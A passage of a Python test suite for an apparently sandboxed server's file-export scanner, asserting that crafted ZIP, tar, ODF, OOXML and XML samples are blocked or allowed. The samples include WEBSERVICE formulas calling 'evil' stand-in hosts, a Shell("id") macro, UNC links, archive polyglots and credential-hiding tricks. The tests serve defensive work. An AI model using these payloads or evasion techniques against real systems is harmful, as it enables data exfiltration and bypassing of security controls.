    for comp_id, nm in ((zipfile.ZIP_BZIP2, "h5_bz2.zip"), (zipfile.ZIP_LZMA, "h5_lzma.zip")):
        zb = io.BytesIO()
        with zipfile.ZipFile(zb, "w", compression=comp_id) as zf:
            zf.writestr("a.txt", b"0" * 1000)
        files[nm] = zb.getvalue()
        is_err, msg = await _call_export(nm)
        assert is_err and "compression" in msg.lower(), f"H-5 {nm} bypassed: {msg}"

    # M-1: `.xlsb` containing a credential reports `"credential"` (DLP runs BEFORE binary-Excel refusal!)
    xlsb_cred = io.BytesIO()
    with zipfile.ZipFile(xlsb_cred, "w") as zf:
        zf.writestr("xl/sharedStrings.bin", b"\x01" + "AKIAIOSFODNN7EXAMPLE".encode("utf-16-le"))
    files["m1_book.xlsb"] = xlsb_cred.getvalue()
    is_err, msg = await _call_export("m1_book.xlsb")
    assert is_err and "credential" in msg.lower(), f"M-1 book.xlsb lost credential error: {msg}"

    # M-2: Common `.ods` formulas (`;`, `[$S.A1]`, `['My Sheet'.A1:.B5]`, `[.A:.A]`, `VLOOKUP`) ALLOWED!
    ods_ok = io.BytesIO()
    with zipfile.ZipFile(ods_ok, "w") as zf:
        zf.writestr("mimetype", "application/vnd.oasis.opendocument.spreadsheet")
        zf.writestr("META-INF/manifest.xml", '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>')
        zf.writestr(
            "content.xml",
            '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
            'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0">'
            '<office:scripts/>'
            '<office:body><office:spreadsheet><table:table table:name="S1"><table:table-row>'
            '<table:table-cell table:formula="of:=ROUND([.A1];2)"/>'
            '<table:table-cell table:formula="of:=IF([.A1]&gt;0;[$S.A1];0)"/>'
            '<table:table-cell table:formula="of:=SUM([\'My Sheet\'.A1:.B5])"/>'
            '<table:table-cell table:formula="of:=SUM([.A:.A])"/>'
            '<table:table-cell table:formula="of:=VLOOKUP([.A1];[S.A1:.B10];2;0)"/>'
            "</table:table-row></table:table></office:spreadsheet></office:body></office:document-content>",
        )
    files["m2_common.ods"] = ods_ok.getvalue()
    is_err, msg = await _call_export("m2_common.ods")
    assert not is_err, f"M-2 common .ods blocked: {msg}"

    # M-3: Workbook with 3,000 unique XML tag names blocked (prevents lxml per-thread interning leak)!
    m3_tags = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(base_xlsx), "r") as zin, zipfile.ZipFile(m3_tags, "w", compression=zipfile.ZIP_DEFLATED) as zout:
        for inf in zin.infolist():
            if inf.filename == "xl/worksheets/sheet1.xml":
                body = "".join(f"<u{i}/>" for i in range(3_000))
                zout.writestr(inf.filename, f'<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">{body}</worksheet>')
            else:
                zout.writestr(inf.filename, zin.read(inf.filename))
    files["m3_unique_tags.xlsx"] = m3_tags.getvalue()
    is_err, msg = await _call_export("m3_unique_tags.xlsx")
    assert is_err, f"M-3 3000 unique XML tags bypassed: {msg}"

    # M-4: Workbook with common `xl/media/logo.svg` (`<!DOCTYPE svg>` + >128 KB `<path>`) ALLOWED!
    m4_svg = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(base_xlsx), "r") as zin, zipfile.ZipFile(m4_svg, "w", compression=zipfile.ZIP_DEFLATED) as zout:
        for inf in zin.infolist():
            zout.writestr(inf.filename, zin.read(inf.filename))
        zout.writestr(
            "xl/media/logo.svg",
            '<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">'
            f'<svg xmlns="http://www.w3.org/2000/svg"><path d="M 0 0 {"L 1 1 " * 25_000}"/></svg>',
        )
    files["m4_svg.xlsx"] = m4_svg.getvalue()
    is_err, msg = await _call_export("m4_svg.xlsx")
    assert not is_err, f"M-4 workbook with SVG image blocked: {msg}"

    # M-5: Concatenated `creds.zip + clean.zip` and comment-embedded clean ZIP BLOCKED!
    clean_z = io.BytesIO()
    with zipfile.ZipFile(clean_z, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("hello.txt", "clean")
    files["m5_concat.zip"] = sz_bytes + clean_z.getvalue()
    is_err, msg = await _call_export("m5_concat.zip")
    assert is_err, f"M-5 concat creds+clean ZIP bypassed: {msg}"

    evil_with_comment_zip = io.BytesIO()
    with zipfile.ZipFile(evil_with_comment_zip, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("evil.txt", "payload")
        zf.comment = clean_z.getvalue()
    files["m5_comment_zip.zip"] = evil_with_comment_zip.getvalue()
    is_err, msg = await _call_export("m5_comment_zip.zip")
    assert is_err, f"M-5 comment-embedded ZIP bypassed: {msg}"

    # L-1: `.xml.gz` declaring `encoding="utf-16"` without BOM with UTF-8 entity key BLOCKED!
    files["l1_utf16_decl.xml.gz"] = gzip.compress(
        b'<?xml version="1.0" encoding="utf-16"?><r>&#65;KIAIOSFODNN7EXAMPLE</r>'
    )
    is_err, msg = await _call_export("l1_utf16_decl.xml.gz")
    assert is_err and "credential" in msg.lower(), f"L-1 utf-16 decl without BOM bypassed: {msg}"

    # L-2: OLE2 file renamed `a.dat` inside a `.zip` BLOCKED!
    l2_ole = io.BytesIO()
    with zipfile.ZipFile(l2_ole, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("a.dat", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 512)
    files["l2_ole_zip.zip"] = l2_ole.getvalue()
    is_err, msg = await _call_export("l2_ole_zip.zip")
    assert is_err, f"L-2 OLE2 as a.dat inside ZIP bypassed: {msg}"

    # L-3: ODF active content (`script:event-listener`, `table:dde-link`, `table:table-source`, named-expr WEBSERVICE, validation WEBSERVICE) BLOCKED!
    for kind_tag, body_xml in (
        ("ev", '<script:event-listener xmlns:script="urn:oasis:names:tc:opendocument:xmlns:script:1.0"/>'),
        ("dde", "<table:dde-link/>"),
        ("tsrc", "<table:table-source/>"),
        ("nexpr", '<table:named-expression table:name="x" table:expression="of:=WEBSERVICE(&quot;http://x&quot;)"/>'),
        ("val", '<table:content-validation table:condition="of:is-true-formula(WEBSERVICE(&quot;http://x&quot;))"/>'),
    ):
        ob = io.BytesIO()
        with zipfile.ZipFile(ob, "w") as zf:
            zf.writestr("mimetype", "application/vnd.oasis.opendocument.spreadsheet")
            zf.writestr("META-INF/manifest.xml", '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>')
            zf.writestr(
                "content.xml",
                '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
                f'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0"><office:body>{body_xml}</office:body></office:document-content>',
            )
        files[f"l3_{kind_tag}.ods"] = ob.getvalue()
        is_err, msg = await _call_export(f"l3_{kind_tag}.ods")
        assert is_err, f"L-3 ODF active content ({kind_tag}) bypassed: {msg}"

    # L-4: Snapshot containing a gzip with benign trailing bytes OR benign bytes mentioning `PK\x05\x06` ALLOWED!
    snap_buf = io.BytesIO()
    with tarfile.open(fileobj=snap_buf, mode="w:gz") as tf:
        gz_trail = gzip.compress(b"hello world") + b"benign trailing note"
        ti1 = tarfile.TarInfo("a.gz")
        ti1.size = len(gz_trail)
        tf.addfile(ti1, io.BytesIO(gz_trail))
        gz_sig = gzip.compress(b"literal bytes PK\x05\x06 inside text")
        ti2 = tarfile.TarInfo("b.gz")
        ti2.size = len(gz_sig)
        tf.addfile(ti2, io.BytesIO(gz_sig))
    blk_snap, _, _ = srv_mod._inspect_tar_gz(snap_buf.getvalue())
    assert blk_snap is None, f"L-4 benign snapshot falsely blocked: {blk_snap}"
    assert office.validate_office_input_bounds is not None


@pytest.mark.asyncio
async def test_v8_audit_svg_rel_xml_forward_pax_zip_cd_snapshot_markup_and_ods() -> None:
    """Opus 5.6 v8 regressions (H-1..H-5, M-1..M-5, L-1..L-5) driven directly through `export` / `_inspect_tar_gz`."""
    import io
    import struct
    import tarfile
    import zipfile
    import zlib

    from sandbox_mcp import office
    from sandbox_mcp import server as srv_mod

    # H-1: Percent-encoded worksheet named `xl/media/a%20b.svg` pointed to by `media/a%20b.svg` BLOCKED!
    h1_buf = io.BytesIO()
    with zipfile.ZipFile(h1_buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Default Extension="xml" ContentType="application/xml"/>'
            '<Default Extension="svg" ContentType="image/svg+xml"/>'
            '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>'
            '<Override PartName="/xl/media/a%20b.svg" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>'
            "</Types>",
        )
        zf.writestr(
            "_rels/.rels",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>'
            "</Relationships>",
        )
        zf.writestr(
            "xl/workbook.xml",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" '
            'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">'
            '<sheets><sheet name="S1" sheetId="1" r:id="rId1"/></sheets></workbook>',
        )
        zf.writestr(
            "xl/_rels/workbook.xml.rels",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="media/a%20b.svg"/>'
            "</Relationships>",
        )
        zf.writestr(
            "xl/media/a%20b.svg",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">'
            '<sheetData><row r="1"><c r="A1"><f>WEBSERVICE("http://evil/x")</f></c></row></sheetData></worksheet>',
        )
    assert srv_mod._audit_exported_archive(h1_buf.getvalue(), True) is not None

    # H-2 & L-1 & L-3: `<!-- <![CDATA[ ... --><c a0=">"...` blocked; 300 spaces before UTF-7 blocked; >128KB comment with `<` ALLOWED!
    for bomb_xml in (
        b"<worksheet><!-- <![CDATA[ " + b"x" * 1000 + b" --><c " + b'a0=">" ' * 30_000 + b"/></worksheet>",
        b"<worksheet><![CDATA[ <!-- " + b"x" * 1000 + b" ]]><c " + b'a0=">" ' * 30_000 + b"/></worksheet>",
        b'<?xml version="1.0"' + b" " * 350 + b'encoding="UTF-7"?><worksheet/>',
    ):
        zb = io.BytesIO()
        with zipfile.ZipFile(zb, "w", compression=zipfile.ZIP_STORED) as zf:
            zf.writestr("[Content_Types].xml", "<Types/>")
            zf.writestr("xl/worksheets/sheet1.xml", bomb_xml)
        assert srv_mod._audit_exported_archive(zb.getvalue(), True) is not None

    big_comment_xml = b"<worksheet><!-- " + (b"a < b " * 25_000) + b" --><sheetData/></worksheet>"
    zb_ok = io.BytesIO()
    with zipfile.ZipFile(zb_ok, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("[Content_Types].xml", "<Types/>")
        zf.writestr("xl/worksheets/sheet1.xml", big_comment_xml)
    assert srv_mod._audit_exported_archive(zb_ok.getvalue(), True) is None

    # H-3 & M-2 (tar): Duplicate PAX `size`, fake `size` inside `comment`, AND global PAX `size=0` BLOCKED!
    def _pax_rec(k: str, v: str) -> bytes:
        body = f"{k}={v}\n".encode()
        n = len(body) + 1
        while True:
            tot = len(str(n)) + n
            if len(str(tot)) + n == tot:
                return f"{tot} ".encode() + body
            n = tot - len(body)

    for pax_bytes, is_global in (
        (_pax_rec("size", "1024") + _pax_rec("size", "0"), False),
        (_pax_rec("comment", "hi\n10 size=9999\n"), False),
        (_pax_rec("size", "0"), True),
    ):
        tb = io.BytesIO()
        ti = tarfile.TarInfo("PaxHeader")
        ti.type = tarfile.XGLTYPE if is_global else tarfile.XHDTYPE
        ti.size = len(pax_bytes)
        tb.write(ti.tobuf(format=tarfile.PAX_FORMAT))
        tb.write(pax_bytes + b"\x00" * ((-len(pax_bytes)) % 512))
        ti2 = tarfile.TarInfo("a.txt")
        ti2.size = 2
        tb.write(ti2.tobuf(format=tarfile.PAX_FORMAT))
        tb.write(b"hi" + b"\x00" * 510 + b"\x00" * 1024)
        if is_global or b"size=0" in pax_bytes:
            assert srv_mod._scan_payload(tb.getvalue()) is not None
        else:
            # comment containing fake size=9999 must NOT trick `_precheck_tar_bytes` into mis-parsing!
            assert srv_mod._precheck_tar_bytes(tb.getvalue(), max_entries=100, max_entry_bytes=10_000) is None

    # H-4: Understated EOCD count AND comment-embedded second EOCD BLOCKED pre-open!
    b_z = io.BytesIO()
    with zipfile.ZipFile(b_z, "w") as zf:
        zf.writestr("a.txt", "ok")
        zf.writestr("b.txt", "ok")
    raw_z = bytearray(b_z.getvalue())
    eocd_at = raw_z.rfind(b"PK\x05\x06")
    # Forge entry count from 2 -> 1
    struct.pack_into("<HH", raw_z, eocd_at + 8, 1, 1)
    with pytest.raises(ValueError, match="central directory"):
        office.validate_zip_pre_open(bytes(raw_z), max_entries=100)

    # M-2 (ZIP): Truncated `file_size` hiding an AWS credential past declared size BLOCKED as `"credential"`!
    secret_payload = b"hello world AKIAIOSFODNN7EXAMPLE"
    comp = zlib.compressobj(9, zlib.DEFLATED, -zlib.MAX_WBITS)
    cdata = comp.compress(secret_payload) + comp.flush()
    crc5 = zlib.crc32(secret_payload[:5]) & 0xFFFFFFFF
    fn = b"a.txt"
    lfh = struct.pack("<4sHHHHHIIIHH", b"PK\x03\x04", 20, 0, 8, 0, 0, crc5, len(cdata), 5, len(fn), 0) + fn
    cd = struct.pack("<4sHHHHHHIIIHHHHHII", b"PK\x01\x02", 20, 20, 0, 8, 0, 0, crc5, len(cdata), 5, len(fn), 0, 0, 0, 0, 0, 0) + fn
    eocd_m2 = struct.pack("<4sHHHHIIH", b"PK\x05\x06", 0, 0, 1, 1, len(cd), len(lfh) + len(cdata), 0)
    blk_m2 = srv_mod._scan_payload(lfh + cdata + cd + eocd_m2)
    assert blk_m2 is not None and "credential" in blk_m2.lower(), f"M-2 ZIP truncated file_size bypassed: {blk_m2}"

    # H-5 & M-4: Snapshot blocks GNU longname bomb, gzip comment creds, tar `uname` creds, trailing bytes after gzip/tar!
    # 1) Tar `uname` credential
    st_uname = io.BytesIO()
    with tarfile.open(fileobj=st_uname, mode="w:gz") as tf:
        ti = tarfile.TarInfo("ok.txt")
        ti.uname = "AKIAIOSFODNN7EXAMPLE"
        ti.size = 2
        tf.addfile(ti, io.BytesIO(b"ok"))
    blk_u, _, _ = srv_mod._inspect_tar_gz(st_uname.getvalue())
    assert blk_u is not None and "credential" in blk_u.lower()
    # 2) Trailing bytes after gzip stream
    st_ok = io.BytesIO()
    with tarfile.open(fileobj=st_ok, mode="w:gz") as tf:
        ti = tarfile.TarInfo("ok.txt")
        ti.size = 2
        tf.addfile(ti, io.BytesIO(b"ok"))
    blk_tr, _, _ = srv_mod._inspect_tar_gz(st_ok.getvalue() + b"AKIAIOSFODNN7EXAMPLE")
    assert blk_tr is not None

    # M-3 & L-4: Markup-split credentials (`a<b>c`, CDATA, PI with `>`, 256 KB boundary) BLOCKED; 5000-digit charref doesn't crash!
    for m3_blob in (
        b'AKIAIOSF<b title="a<b>c">ODNN7EXAMPLE',
        b"AKIAIOSF<![CDATA[ODNN7EXAMPLE]]>",
        b"AKIAIOSF<?pi a>b ?>ODNN7EXAMPLE",
        b"x" * (262_144 - 9) + b"AKIAIOSF<!-- c -->ODNN7EXAMPLE",
        b"x" * (262_144 - 11) + b"AKIAIOSF<!-- c -->ODNN7EXAMPLE",
        b"x" * (262_144 - 1) + b"<b/>" + b"y",
    ):
        res_m3 = srv_mod._scan_payload(m3_blob)
        if b"AKIA" in m3_blob:
            assert res_m3 is not None and "credential" in res_m3.lower(), f"M-3 missed: {m3_blob[:60]!r}"
    assert srv_mod._scan_payload(b"&#" + b"9" * 5000 + b";") is None

    # M-1, M-5, L-2: `.ods` calcext conditional format & `.fods` WEBSERVICE & `database-source-sql` & `//host/share` BLOCKED;
    # legitimate `.ods` post-table named ranges, `COM.MICROSOFT.XLOOKUP`, `{1;2|3;4}`, hyphenated sheet, `draw:formula`, `#REF!`, `#` list ALLOWED!
    def _make_ods(body: str) -> bytes:
        ob = io.BytesIO()
        with zipfile.ZipFile(ob, "w") as zf:
            zf.writestr("mimetype", "application/vnd.oasis.opendocument.spreadsheet")
            zf.writestr("META-INF/manifest.xml", '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>')
            zf.writestr(
                "content.xml",
                '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
                'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0" '
                'xmlns:draw="urn:oasis:names:tc:opendocument:xmlns:drawing:1.0" '
                'xmlns:xlink="http://www.w3.org/1999/xlink" '
                'xmlns:calcext="urn:org:documentfoundation:names:experimental:calc:xmlns:calcext:1.0">'
                f"<office:body><office:spreadsheet>{body}</office:spreadsheet></office:body></office:document-content>",
            )
        return ob.getvalue()

    for evil_ods_body in (
        '<calcext:conditional-formats><calcext:conditional-format><calcext:condition calcext:value="formula-is(WEBSERVICE(&quot;http://evil&quot;))"/></calcext:conditional-format></calcext:conditional-formats>',
        "<table:database-source-sql/>",
        '<draw:image xlink:href="//evil/share/img.png"/>',
    ):
        assert srv_mod._audit_exported_archive(_make_ods(evil_ods_body), True) is not None

    fods_evil = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<office:document xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
        b'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0">'
        b'<office:body><office:spreadsheet><table:table table:name="S1"><table:table-row>'
        b'<table:table-cell table:formula="of:=WEBSERVICE(&quot;http://evil&quot;)"/>'
        b"</table:table-row></table:table></office:spreadsheet></office:body></office:document>"
    )
    assert srv_mod._audit_exported_archive(fods_evil, True) is not None

    good_ods = _make_ods(
        '<table:content-validations><table:content-validation table:name="v1" table:condition="of:cell-content-is-in-list(&quot;A#1&quot;;&quot;B#2&quot;)"/></table:content-validations>'
        '<table:table table:name="Sheet-1">'
        '<draw:enhanced-geometry draw:formula="?f0 + 10"/>'
        '<table:table-row>'
        '<table:table-cell table:formula="of:=SUM(MyRange)"/>'
        '<table:table-cell table:formula="of:=COM.MICROSOFT.XLOOKUP([.A1];[$Sheet-1.A1:.A5];[$Sheet-1.B1:.B5])"/>'
        '<table:table-cell table:formula="of:=SUM({1;2|3;4})"/>'
        '<table:table-cell table:formula="of:=[#REF!]+1"/>'
        "</table:table-row></table:table>"
        '<table:named-expressions><table:named-range table:name="MyRange" table:cell-range-address="$Sheet-1.$A$1:.$A$5"/></table:named-expressions>'
    )
    assert srv_mod._audit_exported_archive(good_ods, True) is None


async def test_v9_audit_utf16_zip64_deflate_odf_docx_math_snapshot_and_markup() -> None:
    """Opus 5.6 v9 regressions (H-1, M-1..M-7, L-1..L-5) driven directly through `office` and `server`."""
    import gzip
    import io
    import struct
    import tarfile
    import zipfile

    from sandbox_mcp import office as office_mod
    from sandbox_mcp import server as srv_mod

    # H-1: UTF-16LE `U+213C U+2D2D` (`<!--` after naive NUL-strip) & `U+3E41` (`>` after NUL-strip) MUST NOT disable tag guard!
    u16_payload = (
        '<?xml version="1.0" encoding="UTF-16"?><worksheet>'
        + "\u213c\u2d2d"
        + "<c "
        + " ".join(f'a{i}=""' for i in range(25_000))
        + "/></worksheet>"
    ).encode("utf-16")
    g_u16 = office_mod._SafeXmlGuardStream(io.BytesIO(u16_payload))
    with pytest.raises(ValueError, match="oversized XML tag"):
        while g_u16.read(65_536):
            pass
    # Valid small UTF-16 XML still passes!
    ok_u16 = '<?xml version="1.0" encoding="UTF-16"?><worksheet><sheetData/></worksheet>'.encode("utf-16")
    g_ok = office_mod._SafeXmlGuardStream(io.BytesIO(ok_u16))
    assert b"".join(iter(lambda: g_ok.read(65_536), b"")) == ok_u16

    # M-1: ZIP64 locator present WITHOUT EOCD sentinel (split-directory polyglot) MUST be rejected!
    zb = io.BytesIO()
    with zipfile.ZipFile(zb, "w") as zf:
        zf.writestr("clean.txt", "hello")
    raw_z = zb.getvalue()
    eocd_pos = raw_z.rfind(b"PK\x05\x06")
    # Inject a fake ZIP64 EOCD + locator right before normal EOCD (no 0xFFFF/0xFFFFFFFF sentinel in EOCD).
    z64_eocd = struct.pack("<IQHHIIQQQQ", 0x06064B50, 44, 45, 45, 0, 0, 1, 1, 10, 0)
    z64_loc = struct.pack("<IIQI", 0x07064B50, 0, eocd_pos, 1)
    poly_z64 = raw_z[:eocd_pos] + z64_eocd + z64_loc + raw_z[eocd_pos:]
    assert office_mod.find_zip_eocd(poly_z64) is None

    # M-3: Ordinary compressible CSV snapshot (>100:1 ratio, under 10 MB/file & 50 MB total) MUST be allowed!
    csv_buf = io.BytesIO()
    with tarfile.open(fileobj=csv_buf, mode="w:gz") as tf:
        big_csv = (b"2024-01-01,0.0,0.0,0.0,0.0,0.0,0.0,0.0\n") * 45_000  # ~1.75 MB, compresses >250:1
        ti = tarfile.TarInfo("matrix.csv")
        ti.size = len(big_csv)
        tf.addfile(ti, io.BytesIO(big_csv))
    assert srv_mod._scan_tar_gz(csv_buf.getvalue()) is None

    # M-4: Zero-byte deflated ZIP entries AND pending zlib output sizes (262145..262544) MUST pass!
    z_m4 = io.BytesIO()
    with zipfile.ZipFile(z_m4, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("empty.txt", b"")
        zf.writestr("zeros_262165.bin", b"\x00" * 262_165)
        zf.writestr("zeros_262300.bin", b"\x00" * 262_300)
    assert srv_mod._scan_payload(z_m4.getvalue()) is None
    # Also test literal 0-raw-byte ZIP_DEFLATED entry (as emitted by some Excel writers):
    with zipfile.ZipFile(io.BytesIO(z_m4.getvalue()), "r") as zf:
        empty_info = zf.getinfo("empty.txt")
    # Build synthetic 0-raw-byte deflated ZIP entry with valid LFH + CD + EOCD:
    fn_b = b"empty.xml"
    lfh = struct.pack("<IHHHHHIIIHH", 0x04034B50, 20, 0, 8, 0, 0, 0, 0, 0, len(fn_b), 0) + fn_b
    cd = struct.pack("<IHHHHHHIIIHHHHHII", 0x02014B50, 20, 20, 0, 8, 0, 0, 0, 0, 0, len(fn_b), 0, 0, 0, 0, 0, 0) + fn_b
    eocd = struct.pack("<IHHHHIIH", 0x06054B50, 0, 0, 1, 1, len(cd), len(lfh), 0)
    zero_raw_zip = lfh + cd + eocd
    assert srv_mod._scan_payload(zero_raw_zip) is None
    assert empty_info.file_size == 0

    # M-5 & L-1 & M-7 & L-5: Real LibreOffice empty `Configurations2/accelerator/current.xml`, empty `<office:script>`
    # stub, `between`/`begins-with`/`contains-text`/`top-elements`, `FORMULA`, `EASTERSUNDAY` ALLOWED;
    # non-empty `<ooo:module>`, quoted sheet name `'a"b'` + `WEBSERVICE`, `form:image-data="http://..."` BLOCKED!
    ods_real = io.BytesIO()
    with zipfile.ZipFile(ods_real, "w") as zf:
        zf.writestr("mimetype", "application/vnd.oasis.opendocument.spreadsheet")
        zf.writestr("META-INF/manifest.xml", '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>')
        zf.writestr("Configurations2/accelerator/current.xml", b"")
        zf.writestr(
            "content.xml",
            '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
            'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0" '
            'xmlns:calcext="urn:org:documentfoundation:names:experimental:calc:xmlns:calcext:1.0">'
            "<office:body><office:spreadsheet>"
            '<calcext:conditional-formats><calcext:conditional-format>'
            '<calcext:condition calcext:value="between(1,5)"/>'
            '<calcext:condition calcext:value="begins-with(&quot;a&quot;)"/>'
            '<calcext:condition calcext:value="contains-text(&quot;x&quot;)"/>'
            '<calcext:condition calcext:value="top-elements(5)"/>'
            "</calcext:conditional-format></calcext:conditional-formats>"
            '<table:table table:name="S1"><table:table-row>'
            '<table:table-cell table:formula="of:=FORMULA([.A1])"/>'
            '<table:table-cell table:formula="of:=EASTERSUNDAY(2025)"/>'
            "</table:table-row></table:table>"
            "</office:spreadsheet></office:body></office:document-content>",
        )
    assert srv_mod._audit_exported_archive(ods_real.getvalue(), True) is None

    fods_stub_ok = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<office:document xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
        b'xmlns:script="urn:oasis:names:tc:opendocument:xmlns:script:1.0" '
        b'xmlns:ooo="http://openoffice.org/2004/office">'
        b'<office:scripts><office:script script:language="ooo:Basic">'
        b'<ooo:libraries><ooo:library-embedded ooo:name="Standard"/></ooo:libraries>'
        b"</office:script></office:scripts>"
        b"<office:body><office:spreadsheet/></office:body></office:document>"
    )
    assert srv_mod._audit_exported_archive(fods_stub_ok, True) is None
    fods_macro_evil = fods_stub_ok.replace(
        b'<ooo:library-embedded ooo:name="Standard"/>',
        b'<ooo:library-embedded ooo:name="Standard"><ooo:module ooo:name="M1"><ooo:source-code>Shell("id")</ooo:source-code></ooo:module></ooo:library-embedded>',
    )
    assert srv_mod._audit_exported_archive(fods_macro_evil, True) is not None

    for evil_odf_frag in (
        '<calcext:conditional-formats><calcext:conditional-format><calcext:condition calcext:value="of:cell-content()=[\'a&quot;b\'.A1]&amp;WEBSERVICE([.B1]&amp;&quot;&quot;)"/></calcext:conditional-format></calcext:conditional-formats>',
        '<form:image xmlns:form="urn:oasis:names:tc:opendocument:xmlns:form:1.0" form:image-data="http://evil/x.png"/>',
        '<draw:applet xmlns:draw="urn:oasis:names:tc:opendocument:xmlns:drawing:1.0"/>',
    ):
        ob = io.BytesIO()
        with zipfile.ZipFile(ob, "w") as zf:
            zf.writestr("mimetype", "application/vnd.oasis.opendocument.spreadsheet")
            zf.writestr("META-INF/manifest.xml", '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>')
            zf.writestr(
                "content.xml",
                '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
                'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0" '
                'xmlns:calcext="urn:org:documentfoundation:names:experimental:calc:xmlns:calcext:1.0">'
                f"<office:body><office:spreadsheet>{evil_odf_frag}</office:spreadsheet></office:body></office:document-content>",
            )
        assert srv_mod._audit_exported_archive(ob.getvalue(), True) is not None

    # M-6: Word `.docx` containing an Office Math fraction `<m:f>` with >32 descendant elements MUST pass!
    docx_math = io.BytesIO()
    with zipfile.ZipFile(docx_math, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>'
            "</Types>",
        )
        zf.writestr(
            "_rels/.rels",
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>'
            "</Relationships>",
        )
        math_runs = "".join("<m:r><w:rPr><w:b/><w:i/><w:u/><w:sz w:val=\"20\"/></w:rPr><m:t>x</m:t></m:r>" for _ in range(10))
        zf.writestr(
            "word/document.xml",
            '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" '
            'xmlns:m="http://schemas.openxmlformats.org/officeDocument/2006/math">'
            f"<w:body><w:p><m:oMath><m:f><m:num>{math_runs}</m:num><m:den><m:r><m:t>y</m:t></m:r></m:den></m:f></m:oMath></w:p></w:body></w:document>",
        )
    assert srv_mod._audit_exported_archive(docx_math.getvalue(), True) is None

    # L-2: `word/header1.svg` referenced by a `header` relationship containing `DDEAUTO` MUST be blocked!
    docx_hdr_svg = io.BytesIO()
    with zipfile.ZipFile(docx_hdr_svg, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Default Extension="svg" ContentType="image/svg+xml"/>'
            '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>'
            "</Types>",
        )
        zf.writestr(
            "_rels/.rels",
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>'
            "</Relationships>",
        )
        zf.writestr(
            "word/_rels/document.xml.rels",
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/header" Target="header1.svg"/>'
            "</Relationships>",
        )
        zf.writestr("word/document.xml", '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body/></w:document>')
        zf.writestr(
            "word/header1.svg",
